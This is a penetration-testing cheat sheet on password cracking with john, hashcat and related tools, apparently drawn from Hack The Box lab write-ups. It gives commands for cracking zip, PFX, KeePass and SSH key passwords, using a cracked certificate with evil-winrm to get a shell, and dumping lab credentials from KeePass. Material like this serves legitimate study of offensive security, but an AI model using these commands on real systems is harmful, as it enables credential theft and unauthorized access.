

#### John
```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

##### zip2john (password protected Zip)
Use zip2john to access password protected zip, it creates a crackable hash of password which we can crack by john
```
zip2john winrm_backup.zip > winrm_backup.hash
```
Note the hashcat cant crack such hash we can only use john for this
```
john  --wordlist=~/Downloads/rockyou.txt  winrm_backup.hash 
```

##### pfx2john

A .pfx file typically represents the PKCS#12 format, containing both a public and private key for a user. if you can get access to this file, you’ll be able to get a shell over WinRM or other.

[This post](https://www.ibm.com/docs/en/arl/9.7?topic=certification-extracting-certificate-keys-from-pfx-file) shows the openssl commands to extract the private key and certificate (public key) from a .pfx file.
```
openssl pkcs12 -in [yourfile.pfx] -nocerts -out [drlive.key]
```

However in our case we are prompted for a password
```
└─$ openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out legacyy_dev_auth.key
Enter Import Password:
Mac verify error: invalid password?
```
We can use `pfx2john.py` to generate a hash for this which John can crack
```
pfx2john legacyy_dev_auth.pfx > pfx.hash
```
```
john  --wordlist=~/Downloads/rockyou.txt  pfx.hash 
```
Enter the password and a passphrase which you can remember
```
└─$ openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out legacyy_dev_auth.key
Enter Import Password:
Enter PEM pass phrase:
Verifying - Enter PEM pass phrase:
```
Dump the certificate
```
└─$ openssl pkcs12 -in legacyy_dev_auth.pfx -clcerts -nokeys -out legacyy_dev_auth.crt
Enter Import Password:
```
Now both files exist
```
└─$ ls legacyy_dev_auth.*
legacyy_dev_auth.crt  legacyy_dev_auth.key  legacyy_dev_auth.pfx
```
Now we can use this public key Certificate and the private Key with Winrm to get shell
```
# -S - Enable SSL, because I’m connecting to 5986;
# -c legacyy_dev_auth.crt - provide the public key certificate
# -k legacyy_dev_auth.key - provide the private key
# -i timelapse.htb - host to connect to

evil-winrm -i timelapse.htb -S -k legacyy_dev_auth.key -c legacyy_dev_auth.crt
```
##### Keypass2John 

CEH.kdbx  - Thats a KeePass database, a local password manager in windows



https://0xdf.gitlab.io/2022/04/14/htb-jeeves.html#crack-master-password

```
PS C:\Users\kohsuke\Documents> ls


    Directory: C:\Users\kohsuke\Documents


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        9/18/2017   1:43 PM           2846 CEH.kdbx 
```

That’s a KeePass database, a local password manager. (https://keepass.info/)

With KeePass, to get things out of the database, we need the master password. I’ll use the keepass2john script to create a hash the represents the password:

```
oxdf@hacky$ keepass2john CEH.kdbx 
CEH:$keepass$*2*6000*0*1af405cc00f979ddb9bb387c4594fcea2fd01a6a0757c000e1873f3c71941d3d*3869fe357ff2d7db1555cc668d1d606b1dfaf02b9dba2621cbe9ecb63c7a4091*393c97beafd8a820db9142a6a94f03f6*b73766b61e656351c3aca0282f1617511031f0156089b6c5647de4671972fcff*cb409dbc0fa660fcffa4f1cc89f728b68254db431a21ec33298b612fe647db48
oxdf@hacky$ keepass2john CEH.kdbx > CEH.kdbx.hash
```
I’ll use hashcat to crack it. I’ll need the --user flag as the hash starts with [username]:. hashcat now can automatically detect the hash type (most of the time), and it works here:
```
$ hashcat CEH.kdbx.hash /usr/share/wordlists/rockyou.txt --user
...[snip]...
Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

13400 | KeePass 1 (AES/Twofish) and KeePass 2 (AES) | Password Manager
...[snip]...
$keepass$*2*6000*0*1af405cc00f979ddb9bb387c4594fcea2fd01a6a0757c000e1873f3c71941d3d*3869fe357ff2d7db1555cc668d1d606b1dfaf02b9dba2621cbe9ecb63c7a4091*393c97beafd8a820db9142a6a94f03f6*b73766b61e656351c3aca0282f1617511031f0156089b6c5647de4671972fcff*cb409dbc0fa660fcffa4f1cc89f728b68254db431a21ec33298b612fe647db48:moonshine1
...[snip]...
```
I’ll use kpcli to extract passwords from the KeePass database. To connect, I just give it the kdb file and enter the master password when prompted:
```
oxdf@hacky$ kpcli --kdb CEH.kdbx

# find . will list all the passwords:

kpcli:/> find .
Searching for "." ...
 - 8 matches found and placed into /_found/
Would you like to list them now? [y/N] 
=== Entries ===
0. Backup stuff                                                           
1. Bank of America                                   www.bankofamerica.com
2. DC Recovery PW                                                         
3. EC-Council                               www.eccouncil.org/programs/cer
4. It's a secret                                 localhost:8180/secret.jsp
5. Jenkins admin                                            localhost:8080
6. Keys to the kingdom                                                    
7. Walmart.com                                             www.walmart.com


# show -f [num] will print each of those passwords:

kpcli:/> show -f 0

 Path: /CEH/
Title: Backup stuff
Uname: ?
 Pass: aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00
  URL: 
Notes: 

kpcli:/> show -f 1

 Path: /CEH/
Title: Bank of America
Uname: Michael321
 Pass: 12345
  URL: https://www.bankofamerica.com
Notes: 

kpcli:/> show -f 2

 Path: /CEH/
Title: DC Recovery PW
Uname: administrator
 Pass: S1TjAtJHKsugh9oC4VZl
  URL: 
Notes: 

kpcli:/> show -f 3

 Path: /CEH/
Title: EC-Council
Uname: hackerman123
 Pass: pwndyouall!
  URL: https://www.eccouncil.org/programs/certified-ethical-hacker-ceh
Notes: Personal login

kpcli:/> show -f 4

 Path: /CEH/
Title: It's a secret
Uname: admin
 Pass: F7WhTrSFDKB6sxHU1cUn
  URL: http://localhost:8180/secret.jsp
Notes: 

kpcli:/> show -f 5

 Path: /CEH/
Title: Jenkins admin
Uname: admin
 Pass: 
  URL: http://localhost:8080
Notes: We don't even need creds! Unhackable! 

kpcli:/> show -f 6

 Path: /CEH/
Title: Keys to the kingdom
Uname: bob
 Pass: lCEUnYPjNfIuPZSzOySA
  URL: 
Notes: 

kpcli:/> show -f 7

 Path: /CEH/
Title: Walmart.com
Uname: anonymous
 Pass: Password
  URL: http://www.walmart.com
Notes: Getting my shopping on


```

##### ssh2john

Cracking Private Key
```
ssh2john id_ecdsa > id_ecdsa.hash
```
```
john --wordlist=/usr/share/wordlists/rockyou.txt id_ecdsa.hash
```

#### Hashcat 
```
hashcat -m 0 -a 0 md5.txt rockyou.txt
hashcat -m 13100  -a 0 kerberoshash ~/Downloads/rockyou.txt

# (note -hashcat automatically detects mode if not provided)

hashcat hash.kerb ~/Downloads/rockyou.txt 

hashcat hashes -m0 ~/Downloads/rockyou.txt --force --show

# Password Safe V3 database - https://0xdf.gitlab.io/2025/04/19/htb-administrator.html#access-password-safe

hashcat -m 5200 Backup.psafe3 /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt 

```

#### Unshadow
```
unshadow passwd.txt shadow.txt > crackme.txt
```
